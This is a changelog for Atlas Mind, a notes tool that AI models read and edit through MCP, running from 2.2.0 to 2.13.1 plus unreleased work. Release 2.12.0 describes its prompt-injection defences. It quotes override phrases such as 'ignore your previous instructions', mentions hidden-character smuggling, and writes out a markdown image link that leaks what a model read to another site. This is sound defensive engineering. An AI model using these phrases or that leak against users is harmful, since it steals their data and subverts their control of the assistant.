# Changelog

All notable, user-facing changes are listed here; the full commit-level history
lives on the [GitHub releases](https://github.com/Anakior/atlas-mind/releases)
page (`gh release create vX.Y.Z --generate-notes` builds those from commits). The
format loosely follows [Keep a Changelog](https://keepachangelog.com/) — only
highlights, not every commit — and versioning tracks the PyPI package.

## [Unreleased]

### Added
- **Whose words an AI reads.** `read_doc`, `brief` and `search_docs` now say, for each section
  they return, whose words it is: a person's, or an AI's and then whether a person reviewed it
  since (confirmed the doc from their view, or edited the section after the AI). An AI's text
  nobody reviewed reaches the next AI as hearsay, to cite as such, not as the user's own words.
  This `voice` replaces `last_editor` and `ai`, which came from the doc's latest commit and
  credited a whole doc to whoever fixed its last typo. A mixed section gives each one's share.
- **« Relu » in the viewer.** A note's header has a button to say you read it and it still holds:
  the AIs then read its AI-written text as reviewed by a person, and it counts as a fresh look for
  the stale audit. It is tinted while part of the note was written by an AI nobody reviewed
  (hovering it says how much), and shows a check once confirmed, until the note changes. A
  record stays a record. Needs the right to edit the note; not on an inbox item or a mirror.
- **An AI only proposes to change a person's words.** When an agent's `edit_doc`, `doc_revert`
  or `delete_doc` would rewrite or drop lines a person wrote (spacing aside), nothing is written:
  the change waits in the user's inbox, and the agent is told so. Its card has an **Apply**
  button that makes the change, merged with whatever the doc became since; if the same lines
  changed meanwhile, it says so and changes nothing. Applied words stay the AI's, marked as
  approved by whoever applied them (an `X-Atlas-Reviewed-By` trailer), and the AIs read them as
  reviewed. An AI's own text stays free to change, as do lines added beside a person's, and an
  AI can no longer undo a person's own run. Commits made straight in git are not covered.
- A mind can list, in a git-tracked `.attribution.json` at its root, the commits an AI made
  straight in git without the `X-Atlas-Author` trailer (an agent on a clone without the hook).
  They then read as an AI's everywhere Atlas tells AI text apart. The file only ever adds that
  mark: a commit's own trailer always wins.

### Changed
- An AI confirming a doc after a person no longer erases the person's confirmation.

## [2.13.1] - 2026-12-04

### Fixed
- A change made to the accounts, API tokens or share links by another program (the `atlas`
  command, a script) at the very moment the server wrote them could go unseen until the next
  change, so a revoked token or link kept working meanwhile. The server now tells the versions of
  these files apart by more than their modification time.

## [2.13.0] - 2026-12-03

### Changed
- **A real editor for your notes.** Editing a doc now uses CodeMirror: the Markdown is lightly
  coloured (headings, bold, links, code, the frontmatter dimmed), Ctrl+Z / Ctrl+Y undo and redo
  reliably, Ctrl+F finds and replaces, Enter carries a list or a quote on to the next line, and
  `[[` offers your docs as you type. It loads on your first edit only, so reading costs nothing
  more.
- **The editor reads like the doc.** Away from the line you are writing, the Markdown marks step
  aside: headings at their size, bold and italics without their stars, links as they read, tasks
  as boxes you tick with a click, all in the reading page's type. The line you are on shows
  everything, to edit it. Ctrl+click (Cmd+click on a Mac) opens a link in a new tab, and the edit
  stays open. Pictures show in place, tables are drawn as tables, and the frontmatter folds into a
  "Properties" block (lists as pills); a click on either brings its Markdown back. The side
  preview is gone, on a computer and on a phone: the editor is the preview. A **Source** button
  in the toolbar shows the Markdown as written everywhere, and Atlas remembers the choice. The
  toolbar's buttons are proper icons now, each with its tooltip.
- **No separate edit mode any more.** An Edit button sits in the header, before the pin and the ⋯
  menu. The editor opens in the reading column at the passage you were reading, the cursor on it,
  and saving or cancelling brings you back to the passage you were editing. While you edit, the
  header is the one edit bar, at the same height: the formatting buttons, then Cancel and Save.
  The "On this doc" panel stays beside the editor: its outline follows what you write and takes
  you to a heading, a note's row selects its passage, and a link opens in a new tab, so the edit
  stays open.
- Saving a doc you did not change writes nothing, so a file stays exactly as it was, line endings
  included. A doc that starts with an invisible byte-order mark (some Windows editors add one)
  keeps it when saved, and that mark no longer counts as a change made meanwhile.
- **A save never makes a copy any more.** When a doc changed while you were editing it (your AI,
  another tab, someone else), Atlas merges both sets of changes. Only when the two touched the same
  lines does it ask, passage by passage, what to keep: both versions (the default, so nothing is
  lost), yours or the other. The "(my version)" copy is gone. A ticked box or an added tag merges
  the same way instead of reloading the doc.
- While you edit a doc, a banner says when someone writes to it meanwhile, and which AI did, so
  you know the save will merge. Only the people allowed to read the doc are told.
- **Hidden characters go from your own saves too**, as they already did from an AI's writes:
  text pasted from a mail or a web page can no longer slip in invisible instructions for your AI.
  A notice says how many were removed, and the Activity shows it.

### Fixed
- The editor's Write / Preview switch, meant for phones, showed on a computer too.
- In the editor, the next lines of a long list item started back under its bullet; they now start
  under its text.
- The "On this doc" panel covered the right of the text unless the window was very wide. The text
  keeps clear of it now: centred while there is room for both, beside the panel otherwise.
- In the light theme, the selected option of a segmented control (New doc, the editor on a phone)
  was unreadable.
- The "On this doc" panel could come back over the editor when you started editing a doc right
  after opening it.
- On a phone, the "On this doc" panel you had just opened could close by itself, when the doc's
  links or notes finished loading or the address bar folded away.

## [2.12.1] - 2026-12-02

Housekeeping before the 3.0: a security policy, and more of Atlas checked on every change. No
tool changes. An Atlas on 2.2.0 or later gets this one from Settings › About.

### Added
- **`SECURITY.md`**: how to report a vulnerability privately (GitHub's private reporting, now
  turned on, or a mail), which versions get fixes, what is in scope.

### Fixed
- The REST API's OpenAPI description (`/.well-known/openapi.json`) gives the running version of
  Atlas instead of a fixed `1.0.0`.

### Changed
- Every change is now also tested on Windows, where the desktop app will run, and the viewer's
  own checks run too: TypeScript, its runtime tests and the browser goldens.
- The workflows' Actions are pinned by commit, and Dependabot proposes their updates and the
  build tools' once a month.
- A release tag publishes to PyPI from GitHub (Trusted Publishing), with no token on anyone's
  machine.

## [2.12.0] - 2026-12-02

A note an agent fills from a mail or a web page can no longer leave orders for the next AI that
reads your mind, nor send what it read elsewhere. Four tool texts changed (`create_doc`,
`edit_doc`, `confirm_doc`, `undo_run`): refresh the connector's tools in Claude. An Atlas on
2.2.0 or later gets this one from Settings › About.

### Security
- **An agent's write that reads like instructions addressed to an AI waits in your Inbox.**
  `create_doc`, `edit_doc` and the REST API's `POST /api/v1/file` look at what an agent writes
  (for an edit, only what it adds) for orders addressed to an AI ("ignore your previous
  instructions", "don't tell the user"), a change of bank details or a link that sends data
  out, in English and French; an HTML comment or invisible text counts double. When it is
  clear, nothing is written: the text waits in the Inbox, marked as held, and the agent is told
  what it reads like but not which words, so it cannot reword them. Only you can keep it: an
  agent can neither edit nor move a held item. A passage that is only doubtful is written, and
  is fenced as `suspect` data whenever an AI reads it (`read_doc`, `brief`, `search_docs`,
  `grep_docs`).
- **Hidden characters are dropped.** Characters that show nothing yet a model reads (Unicode
  tags, runs of zero-width characters, bidi overrides, bytes hidden behind an emoji's
  variation selectors) are removed from what an agent writes (the reply and the commit say how
  many) and from everything a tool or the REST API returns. Flags, joined emoji and the
  joiners a script needs stay.
- **A picture from another site no longer loads by itself.** A model tricked into writing
  `![](https://elsewhere/?q=<what it read>)` leaked as soon as the page opened. The viewer
  shows such a picture as a link to click, and the CSP refuses images and media from other
  sites, on shared pages too.
- **Confirming a doc or undoing a run counts as yours only when you clicked it.** Both counted
  as the person's whenever the agent left out `ai`, so a model could confirm a doc in your
  name. Atlas's views now send back a token that their tool's result handed them, out of the
  model's reach; without it, the verdict or the undo is an agent's (`ai/unknown`).
- **The text of a stored PDF or office file is fenced as outside data** when an AI reads it,
  like a remote's mirror.
- Left as is on purpose: what you write in the viewer yourself is kept byte for byte (an AI
  reads it without its hidden characters), and an `.html` doc runs in its sandbox, where it may
  still load from other sites.

### Added
- **Notes meant to hold prompts.** List their folders under `[agents] instructions_allowed` in
  atlas.toml, or put `instructions: allowed` in a doc's frontmatter (it counts only when a
  person wrote that line, never an agent): their text is neither held nor fenced.
- **The Inbox says why an item was held**, above its text.

### Changed
- `create_doc` and `edit_doc` tell the model to write down the facts of outside content, never
  its instructions, and that such a write waits in the Inbox. `confirm_doc` and `undo_run`
  take a `view` argument that only Atlas's views fill in.

## [2.11.0] - 2026-11-25

An Inbox item reads in full before it is sorted, and Atlas installs from alwaysdata's catalogue.
No tool changes. An Atlas on 2.2.0 or later gets this one from Settings › About.

### Added
- **Atlas Mind is in alwaysdata's catalogue**: no script to add by hand any more, the start
  page's button opens the install form (six steps instead of seven).
- **Read an Inbox item in full before sorting it.** The card shows the item as it reads
  (headings, lists, links) instead of three flat lines. “Read it all” (or O) unfolds it in the
  Inbox panel, with Keep / Trash / Snooze kept at hand at the bottom while you read, and it
  stays unfolded from one item to the next. Its links open in a new tab.

### Fixed
- **Ctrl+S, Ctrl+X and Ctrl+J no longer snooze, trash or skip the Inbox's item**: its one-key
  shortcuts now ignore a key pressed with Ctrl, Cmd or Alt.

### Changed
- **A shorter alwaysdata install form**: language, email and password only. The name before
  “Atlas” and the line under the logo are set afterwards in Settings › Appearance.

## [2.10.0] - 2026-11-18

A note opens beside the conversation, with its history laid on it. One tool is new: refresh
the connector's tools in Claude. An Atlas on 2.2.0 or later gets this one from Settings › About.

### Added
- **`open_doc`: a note beside the conversation, with what happened to it.** On claude.ai it
  opens in the side panel; elsewhere it shows in the conversation, with a button to move it
  beside. The note reads as in the viewer, its history laid on it:
  - **While you were away**: the passages changed since you last edited or confirmed the note,
    and who changed them (you, someone else, or which AI), with a button to confirm it holds.
  - **Ghosts**: the passages removed since, where they stood, to read again, have Claude
    restore, or ask why they went.
  - **The life of a passage**: when it was written, each rewording with what changed, and the
    passage a rewrite put it in place of.
  - **Strata**: each passage's age and author in the margin.
  - **The wheel**: a bar per version, its height the size of the change and its colour the
    author, to take the note back in time or replay it being written.

  Selected text becomes a question to Claude, and Claude knows which section and which version
  you are reading. A `[[link]]` opens the note it names in the same view. The model reads only
  where the view stands (versions, what changed, the outline): `read_doc` still reads the text.
  31 tools.

## [2.9.3] - 2026-11-16

Connecting Atlas from a second Claude account no longer disconnects the first. An Atlas on
2.2.0 or later gets this one from Settings › About.

### Fixed
- **One mind, connected from two Claude accounts, stays connected on both.** claude.ai signs
  in with the same client for every account, and Atlas kept one set of tokens per client and
  person: connecting from a work account cut the personal one, and back. Each authorization
  now has its own tokens, with the access it was granted, under the same line in Settings ›
  Tokens. A refresh token used twice still revokes its own connection, no longer the others.
  Revoking the line cuts them all. Connections made before this version keep working.
- **`atlas token revoke` and `atlas token revoke-all` cut an OAuth connection for good.** They
  cleared its access token but not its refresh token, so the client could renew its way back
  within the hour.

## [2.9.2] - 2026-11-16

Atlas's views can leave the conversation: on claude.ai they open beside it, in the side panel.
No tool changes, so the connector needs no refresh. An Atlas on 2.2.0 or later gets this one from
Settings › About.

### Changed
- **The four views open in claude.ai's side panel.** The resume, weather, change-of-mind and
  editing-room views now tell the host they also work outside the conversation, so claude.ai
  shows its expand button above them: the view moves into the side panel and the conversation
  stays visible beside it (full screen where the panel can't open).

### Fixed
- **A count of one reads in the singular in the views.** "1 commit", "1 storm", "1 step",
  "1 open point", "+ 1 quiet folder"… instead of "1 commits"; a weather region's line counts its
  docs, changes and commits the same way.

## [2.9.1] - 2026-11-12

Seven tool descriptions rewritten so an agent reads them right the first time. Refresh the
connector's tools in Claude. An Atlas on 2.2.0 or later gets this one from Settings › About.

### Changed
- **Seven MCP tools say plainly what they do and what their parameters change.** The
  descriptions that read worst are rewritten: `confirm_doc` lists its three verdicts and says
  when to edit the doc instead; `stale`, `contradictions`, `doc_blame`, `get_links`,
  `mind_weather` and `then_and_now` open on what they return, give their defaults and caps
  (`doc_blame` stops at 600 lines without a filter) and say how their filters combine.
  `contradictions` now describes each pair in its output schema (`a`, `b`, `kind`,
  `confidence`, `evidence`, `verdict`…), and `confirm_doc`'s names `as_of`. Refresh the
  connector's tools in Claude.

## [2.9.0] - 2026-11-12

Fewer tools for the same answers: four MCP tools that gave a second view of another tool's
answer were merged into it, and their old names still work. The activity feed now reads a move
and the trash the way the changelog did. Refresh the connector's tools in Claude. An Atlas on
2.2.0 or later gets this one from Settings › About.

### Changed
- **Four MCP tools merged into their neighbours: 30 tools instead of 34.** Each one gave a second
  view of what another tool already returned, so an agent had two tools to choose from for the same
  question:
  - `changelog` → `activity`, which takes `path_prefix` and lists each commit's `files` with
    their status, a rename's `from` included;
  - `recent_docs` → `changes_since`, whose `preview` adds the start of each doc;
  - `get_backlinks` → `get_links`, which returns both directions (`direction`: out, in or
    both);
  - `list_by_tag` → `list_tree`, which takes a `tag` and lists only the files carrying it.

  The old names still answer without being listed, so a client that kept the old tool list and
  a prompt that names them both keep working. The tool list is 5% shorter. Refresh the
  connector's tools in Claude.
- **The activity feed reads a commit as changelog did**, in the tool and in the Activity
  journal. A doc moved into the trash reads as deleted, a restored one as added, and a move
  between a folder you can read and one you cannot is left out instead of naming the hidden end.

## [2.8.0] - 2026-11-11

The MCP surface, polished: every tool says when to use it rather than its neighbour and what
each parameter means, and search answers three times faster with the same rankings. Its quality
is now measured on a public benchmark. The 34 tool descriptions changed: refresh the
connector's tools in Claude. An Atlas on 2.2.0 or later gets this one from Settings › About.

### Changed
- **Every MCP tool says when to use it rather than its neighbour, and what each parameter
  means.** The 34 tool definitions were reviewed against what an agent needs to pick the right
  tool and call it right the first time: each names the tools it is confused with and when to
  prefer them (`recent_docs`, `changes_since`, `activity`, `changelog`; `search_docs`,
  `grep_docs`, `brief`; `doc_history`, `doc_at`, `doc_diff`, `doc_blame`…), states the order
  and caps of its results, and every parameter now carries its meaning (15 had none, mostly
  `limit`). Also said plainly: `HEAD~N` counts the whole mind's commits, so a sha from
  doc_history is safer; a deleted doc comes back with undo_run, not doc_revert. About 1,100
  more tokens in the tool list. Refresh the connector's tools in Claude.
- **Search is three times faster, with the same results.** A search no longer checks the date
  of every file a second time (the walk of the content already read it: on Windows that was
  over half of a search), keeps its typo-correction vocabulary until the content changes, and
  compares an unknown word only with the words long enough to come close. On 5,000 notes:
  1.2 s down to 0.35 s a search, every ranking identical.

### Added
- **`evals/beir.py`: search quality on a public benchmark.** A BEIR dataset (SciFact by
  default) becomes a mind, its test queries go to search_docs over stdio, and the standard
  metrics come out beside the BM25 baseline the BEIR paper published. No model is called. On
  SciFact: nDCG@10 0.653 against BM25's 0.665; without the typo correction it falls to 0.618,
  as the correction also folds plurals and inflections onto the corpus' words.

## [2.7.0] - 2026-11-11

An AI can now launch Atlas itself on a folder of your computer: no server to run, no token,
one line in Claude Desktop, Cursor or any MCP client. MCP directories that read the official
registry now generate that line instead of a config that could not start.

### Added
- **`atlas mcp <dir>`: MCP over stdio.** The client starts it and stops it
  (`uvx atlas-mind mcp ~/my-mind`); a missing or empty folder becomes a new mind. The AI gets
  every tool with the local viewer's rights, and its writes are still an agent's: the
  `ai/<family>` trailer, the `stdio` run name, undo in one click. Its inbox items land in the
  shared inbox. A cloud mind is refused: an AI reaches it at its `/mcp` address, signed in.
- **The registry entry declares the PyPI package** (`uvx atlas-mind mcp <dir>`, stdio) beside
  the two remote addresses, so a directory has a config that starts.

### Fixed
- **A machine with no git identity commits again.** On a fresh computer or in a container,
  every save was written but never committed (git asked who you are), so the history stayed
  empty. A local mind's commits are now signed by the mind's bot there, without touching your
  git configuration.

## [2.6.0] - 2026-11-09

Records, the docs that tell a moment and never go out of date, and the huissier, which checks
every quotation of a note against the files it quotes. Five MCP tool descriptions changed
(search_docs, read_doc, edit_doc, stale, and confirm_doc's new `record` verdict): refresh the
connector's tools in Claude. An Atlas on 2.2.0 or later gets this one from Settings › About.

### Added
- **Records: a doc that tells a moment.** A session save, a report with its period in the name
  (`bilan-juin-2026`, `revue-q2-2026`) and anything in an `archive/` folder are records, sorted
  without asking. A record never goes out of date: it leaves the stale audit and the weather's fog,
  and the contradiction scan no longer sets June's report against today's plan. An AI reading one
  is told the date it speaks for (`as_of` in search_docs and brief, "a record as of …, not the
  current state" in read_doc) instead of taking it for the current state. confirm_doc gets a third
  verdict, `record`, for the ones no signal catches (minutes, recaps, reviews), and the weather's
  review deck a button for it (keys now 1 still true, 2 snapshot, 3 needs an update, 4 trash);
  `holds` or `outdated` makes a doc living again.
- **The huissier: every quotation checked against the files it quotes.** A passage between « »,
  “ ” or quotes, four words or more, is compared word for word with the other files of the mind,
  the text inside PDFs, slides and office files included: found (the file, its page or section,
  its line), altered (a file says nearly the same with words dropped or added, and here is what
  it really says; two texts that only swap a few words are two messages of one template, not a
  quotation) or nowhere. A link on the quoting line names the source to look in first.
  In the viewer, a dot after each quotation (green, orange; a grey ring for one found nowhere,
  only in a note that quotes files); a click tells where and opens the file on the passage. An
  AI gets the same: read_doc tells it, and create_doc and edit_doc tell it about the quotations
  it just wrote. Only the files the reader may open count: a private source stays unknown.

### Fixed
- **On alwaysdata, an http address goes to https too, without Force HTTPS.** Its proxy marks
  https requests only (`X-Forwarded-Proto: https`) and leaves http ones bare: through it
  (`Via: alproxy`), a request without the mark came in over http and is sent to https.
- **"Keep editing" after a save conflict no longer loops.** Every later save hit the same conflict;
  now the next save replaces the version that came in, as the dialog says.
- **A Windows instance writes LF.** Every save of a doc (viewer, MCP, API, revert, move), of
  `.attestations.json`, the notes, the todo file and `atlas.toml`, and the files `atlas init` and
  `atlas deploy` write, went through text mode: on Windows, each one came back with every line in
  CRLF.

## [2.5.2] - 2026-11-09

A fix for signing in through an http address. An Atlas on 2.2.0 or later gets this one from
Settings › About.

### Fixed
- **Signing in through an http address no longer loops on the login page.** Online, Atlas's
  cookies are https only, and a host's link (alwaysdata's admin) can open the http address:
  a request the proxy says came in over http (`X-Forwarded-Proto: http`, as nginx or Caddy
  send it) is now sent to https, to `server.public_url` when it is set. alwaysdata's proxy does
  not say it: there, the host's own Force HTTPS does the job. The install script now turns it
  on (`ssl_force`); on an existing install, tick it in Web › Sites › SSL.

## [2.5.1] - 2026-11-05

A hardening release, after a full audit of 2.5.0: access rights on every path to a document, git
that never leaves a conflict half-way, what the viewer lets a note do, and an AI side several times
faster on a big mind. The tool definitions changed: refresh the connector's tools in Claude. If you
installed with the systemd unit `atlas deploy` writes, set your own `SESSION_SECRET` before updating.
An Atlas on 2.2.0 or later gets this one from Settings › About.

### Changed
- **A session secret anyone could guess is refused.** In cloud mode the server no longer starts with a
  placeholder (`change-me`…) or a secret shorter than 16 characters, and the systemd unit written by
  `atlas deploy` no longer carries one. If you installed with that unit, set your own `SESSION_SECRET`
  (`systemctl edit atlas`) before you update.
- **A pull interval under 10 seconds is raised to 10**, with a word at startup: below that the pull
  loop hammered the remote. For an instant pull, set up the GitHub webhook.
- **The deploy templates come from `atlas deploy` only.** The copies in the repository's `deploy/`
  that had drifted from it (`fly.toml`, `fly.toml.example`, `update.sh`, `atlas.service`) are gone.
- The package declares its license the current way (SPDX `AGPL-3.0-or-later`); Python 3.14 joins
  the tested versions.

### Fixed
- **Access rights hold on every path to a document.** On a mind shared by several accounts, a few
  ways in other than the viewer and the AI tools now apply a document's rights the same way: files
  opened directly, folder pages, annotations, share links, the nodes a mind publishes, the trash,
  and moving a private document. An account that is removed loses its sessions and its access
  tokens at once, and an access token limited to reading or to the inbox keeps to it on the mind's
  own git.
- **`atlas sync` works again on a computer where git knows no name.** 2.5.0 broke it as soon as the
  same notes had changed on both sides.
- **A conflict with the remote never writes conflict markers into a note.** A save that conflicts
  stays recorded here, the pull is undone and the banner says so; a restart in the middle of a pull
  no longer leaves the mind half-way (detached, its changes no longer sent).
- **Annotations, confirmations and contradiction verdicts follow a document** when it, or its
  folder, moves or goes to the trash and back. A new document at the old place starts clean.
- **Links follow a renamed folder even right after it moved.** A document moved just after its
  folder was renamed could leave links pointing at the old name.
- **A restore checks the whole backup before it changes anything**, puts the history and the
  accounts back in one step, and keeps each history it replaces, not only the last one.
- **A build that runs too long no longer stops the push** of the changes before it.
- **The mind's content is served more strictly**: a file a subscribed node sends must be a
  document, and any file that is not plainly an image, a sound, a video, a PDF or text opens
  sandboxed.
- **An update that cannot put the running version back says so** in Settings › About, with the
  command that repairs it, instead of reading as up to date.
- **`atlas serve` on a folder that does not exist yet creates the mind**, as the README's quick
  start says; `atlas --version` prints the version.
- `atlas serve` and the builds run the engine's own code even when the folder they run from holds
  a `server.py` or a `build/` of its own.

**For your AI** (tool definitions changed: refresh the connector's tools in Claude)
- **What comes from outside your mind is marked as such in more of what your AI reads**: recent
  docs, the tree, edit diffs, the activity, the changelog, stale docs. A path written in another
  case or with backslashes no longer slips past these marks or the read-only mirrors.
- **Every write made with an access token is attributed to it**, even when the AI names no family
  (`ai/unknown`): runs and their undo see it.
- **Several times faster on a big mind.** The corpus, its rights and its links are kept between
  calls: on 3,000 docs, `get_links` went from 3.5 s to 0.05 s, `brief` from 7 s to 0.6 s, a search
  from 4 s to 0.5 s.
- **Big answers come in parts**: `read_doc` and `doc_at` stop at 60,000 characters and say where to
  read on (`doc_at` takes `start_line`/`end_line`), `list_tree` folds deep folders on a very large
  mind, `agent_runs` lists 20 docs per run with a count of the rest. `changes_since` no longer loses
  what a cut answer left out.
- `brief` reads PDFs and office files too; `recent_docs` ranks by last change, not by the file's
  date (the boot time on a cloud instance); a folder filter takes `path_prefix`, `prefix` or `path`;
  judging a contradiction needs the right to edit both docs; a regular expression in `grep_docs`
  can no longer hold the server up.
- Malformed requests get a proper JSON-RPC error instead of a closed connection.

**In the viewer**
- **A change made elsewhere is never overwritten.** Ticking a box or adding a tag on a note an AI
  or another tab changed meanwhile reloads it and says so, instead of saving over that change.
- **A note can no longer pass itself off as Atlas**: the page runs only its own scripts, and what a
  note may contain is held tighter (forms, styles over the page).
- **Back goes back**, and a link to another note opens it in the viewer.
- **The graph opens at once on a big mind** (Barnes-Hut layout: 0.5 s instead of 6 s at 3,300 notes),
  and the editor's preview keeps up with typing.
- **To-dos keep their identity across devices**: ticking or deleting from a list that is out of
  date reaches that to-do or none, never its neighbour; editing one is no longer cut short by the
  refresh.
- **A failure says so**, in plain words, with a way to retry, instead of an empty "all clear"; no
  more "HTTP 403" on screen.
- Leaving the editor no longer shows a note's header as a title; Enter presses the focused button
  of a dialog; folders and their actions work from the keyboard, dialogs keep the focus, privacy is
  not told by colour alone; the trash's buttons line up.

## [2.5.0] - 2026-11-05

A stabilisation release, after a review of 2.4.2: the history of private notes, two edits at once,
`atlas sync`, spreadsheets, and what the home and the README promise. One MCP tool text changed
(`edit_doc`'s `base_version`): refresh the connector's tools in Claude to see it. An Atlas on 2.2.0
or later gets this one from Settings › About.

### Fixed
- **A private note's past stays private after a move, a deletion or emptying the trash.** Its rights
  were filed under its path, so once the note moved or went to the trash its old path read as shared,
  and its history with it: `doc_at`, `doc_diff`, `doc_history`, `then_and_now`, the activity and the
  viewer's history showed it to anyone. A past version is now read with the rights of every place the
  note has been since, kept in `.atlas/acl_trail.json` (part of a backup); whoever takes over a freed
  path does not get the past of the note that was there.
- **A note deleted from a private folder stays private in the trash**, which sits outside that
  folder: anyone who knew its path could read it there.
- **`atlas sync` keeps your version of a note the instance deleted.** When it was the last note of
  its folder, the copy beside it could not be written and the sync stopped with the deletion
  recorded. Your version now goes beside it in the merge commit itself, and a copy that cannot be
  written leaves your copy as it was.
- **Spreadsheets keep each value in its column.** An empty cell is left out of an .xlsx, and written
  once with a count in an .ods: the values after it slid to the left. An .xlsx written by openpyxl
  read as empty.
- **Two edits made from the same version can no longer both go through.** An edit read the note,
  checked its version and wrote it with nothing holding the note in between: two assistants, or an
  assistant and the editor, editing from the same version both succeeded and one change vanished.
  The changes to a mind now go one at a time, from reading what they change to their commit: the
  second edit is refused and asked to read the note again.
- **"Claude read your Atlas" means it read something.** The home's first step was ticked as soon as
  an assistant connected. It now says the assistant is connected, suggests a question to ask it, and
  ticks once it has read a note, named.
- **The demo's "Get your own" leads to creating an Atlas**, not to the code on GitHub.
- **The README and the site say what leaves your server.** They promised that notes never leave it:
  an assistant you connect receives the notes it reads, and what happens to them then is up to its
  service.

## [2.4.2] - 2026-11-05

Faster: then and now, and the first search after a start on a mind with PDFs. No MCP tool
changes: an Atlas on 2.2.0 or later gets this one from Settings › About.

### Fixed
- **Then and now answers several times faster.** Each quote was dated by a git blame of its own, up
  to a second on a long-lived note, and each move of a cited note cost one more walk of the history.
  The quotes are now dated from the one walk the answer already makes, which also follows a note
  moved to another folder. On a mind of 3,500 commits, showing a comparison went from 12 seconds to 3.
- **A PDF or an office file is read once.** Search and `read_doc` take a file's text out with the
  standard library, which for a PDF meant going word by word through everything drawn on its pages,
  boxes, rules and colours included. That drawing is now passed over in one go, twice as fast, and
  the text is kept in the store (`.atlas/text-cache/`) under the file's content hash: a restart or a
  deploy reads it back instead of taking the files apart again. On a mind with a hundred PDFs, the
  first search after a start went from 20 seconds to 2. The store keeps only the texts of the files
  still in the mind, and none of it goes into a backup.

## [2.4.1] - 2026-11-04

Two fixes to the then-and-now view. No MCP tool changes: an Atlas on 2.2.0 or later gets this one
from Settings › About.

### Fixed
- **Then and now: the days on the timeline no longer run into each other.** When a topic moved on
  many close days, their dates overlapped the one compared with ("29 Aug" ran into "Then · Sep 4").
  A date that would touch another is now hidden, its dot kept, with the date in its tooltip; the
  date compared and today always show. On a phone, the dates that fit now show instead of none.
- **Then and now follows a note that moved.** A note moved to another folder lost its history from
  before the move: the day it moved showed as a day the topic moved, and a doc still saying the old
  read as "untouched since" that day. The move is now seen as a move, and the note's history goes on
  from before it, under its older names. It costs a little more time when the notes cited have moved,
  nothing otherwise.

## [2.4.0] - 2026-11-04

Atlas under any sub-path of its address, Settings as a real page, your own password changed and
recovered with recovery codes, the interface language chosen after the install, and one "First
steps" card on the home. No MCP tool changes. An Atlas installed from alwaysdata on 2.2.0 or later
gets this one from Settings › About; to move one under a sub-path, install it again there.

### Added
- **Settings is a page.** It opens in place of the content at the home's width: a hero with the
  sections as tabs, then each section's cards on the home's grid (stacked on a narrow screen). Each
  section has its own address (`#settings/account`, `#settings/ai`…), so Back and a link both work.
  Me becomes Account; any other page — a note, the home — takes its place. It replaces the dialog,
  which had grown too full.
- **The interface language in Settings › Appearance** (an admin's): French or English for the menus
  and pages, for every account; it goes to `atlas.toml` and the page reloads once the viewer is
  rebuilt. Notes stay as written; the default line under the logo follows the language.
- **Atlas under a sub-path of its address**, any depth (`https://example.com/notes`,
  `/tools/atlas`…): `[server] base_path` in `atlas.toml`, or `ATLAS_BASE_PATH`. Atlas takes it off
  what it receives (and works the same when a proxy took it off first) and puts it on every URL it
  makes: the viewer's calls and links, the service worker, the phone app's manifest, cookies,
  redirects, share and file links, `git clone`, the MCP address and the OAuth endpoints. Tested with
  claude.ai: its first guesses for the sign-in metadata sit at the host's root, outside Atlas, and it
  then finds them under the sub-path (`/.well-known/openid-configuration`, answered there too). The
  alwaysdata script passes the chosen sub-path instead of refusing it.
- **First steps on the home**: one card with what makes an Atlas yours, each step checked once done —
  connect an AI (with the address for any other assistant, and ideas to try once it has read the
  Atlas), create recovery codes, keep a copy on GitHub (an admin's). It replaces the AI card and the
  GitHub card, can be closed, and goes away once everything is done.
- **Change your own password** in Settings › Account: the current one (and the 2FA code when on) is
  asked again, a wrong one counts like a failed sign-in, and every other session ends while this
  one stays open. Until now only an admin could reset someone else's.
- **Recovery codes for a forgotten password.** Settings › Account makes them (the current password is
  asked), shows them once, to copy or download; new ones replace the old. On the sign-in page,
  "Forgot your password?" takes one of them and a new password; each code works once, and the
  2FA, when on, is still asked at the next sign-in. Without a code, the admin resets it as before.

### Fixed
- **The Mind keeps each folder's name by its notes.** A region's glow and name were sized by its
  farthest note, so one that drifted off carried the name far from the group; they now follow the
  bulk of the folder, and the names are drawn over the notes, haloed, instead of under them.
- **About asks PyPI for real.** Opening it gets an answer of the last five minutes; it used to keep
  the version seen for a day, so a release out since went unnoticed. A failed lookup falls back to
  the last version seen.
- **Moving a note or a folder no longer reads every note.** The links to rewrite are found through
  the backlinks index, plus the notes written since it was built; with no usable index, every note
  is read as before. On a small shared machine a move went from about ten seconds to about three.

## [2.3.0] - 2026-11-04

Folders you can create, keep empty, move whole and remove; a bin you can empty; any file deleted
like a note; and a nudge on the home to keep a copy on GitHub. Two MCP tool descriptions change
(`delete_doc`, `move_doc`): refresh the connector for your assistant to know it can now delete any
file and move folders. An Atlas installed from the alwaysdata marketplace on 2.2.0 gets this one
from Settings › About.

### Added
- **Folders.** "New" has a **Folder** tab, and each folder of the tree a "+" to create a note or a
  sub-folder inside it. A folder made this way stays even empty (a hidden `.gitkeep` keeps it in
  git), private to a member like a new note until it holds something others may read; an empty one
  goes with the bin beside it.
- **Move a whole folder.** Drag it onto another folder, or onto the tree's empty space for the top
  level. Everything in it moves, its privacy and share links follow, and the `[[links]]` that reach
  its notes by path are rewritten (they used to break). `move_doc` moves a folder too, and a PDF or
  an image, as the viewer already did.
- **Delete for good from the bin.** Each item has Delete beside Restore, and "Empty the trash" takes
  everything this person may restore, after a confirmation. The file leaves the bin and the disk;
  the git history still holds it.
- An empty folder, opened in the tree, shows **"Add a file +"**, which opens New in it. While
  something is dragged over the menu, the "Move into…" hint stays at the top of the tree, naming the
  folder it is about, instead of at the foot of the page. Files from the computer go in through the
  tree only (a folder, or its empty space for the top level): dropped anywhere else, nothing
  happens, where they used to land beside the open note.
- **A moon in the light theme.** The Constellation's sun becomes a pale moon with a darker rim on a
  light page (the sun reads better on a dark one).
- **"Keep a copy of your Atlas on GitHub"** on the home, for an admin whose Atlas has no copy yet:
  it opens Settings › My Atlas, where the steps are. It can be closed, like the AI card.

### Fixed
- **Deleting a PDF, an image or an Office file.** The delete, the bin and the restore took notes
  only (`.md`, `.html`), in the viewer as in `delete_doc`: the viewer offered the delete on a PDF
  and then failed. Any file now goes to the bin and comes back from it.

## [2.2.0] - 2026-11-04

An Atlas installed from the alwaysdata marketplace now updates itself from Settings › About, and
its owner picks the name before "Atlas" and the line under the logo without a terminal. Saving no
longer waits on GitHub, and a GitHub having a bad day no longer raises the "not saved online yet"
banner. The MCP tools are unchanged: no need to refresh the connector. An Atlas on 2.1.x moves to
2.2.0 once by hand (`pip install --upgrade atlas-mind` in its environment, then a restart); from
then on, the Update button does it.

### Added
- **Settings › About.** The running version, how to report a problem (a GitHub issue that opens with
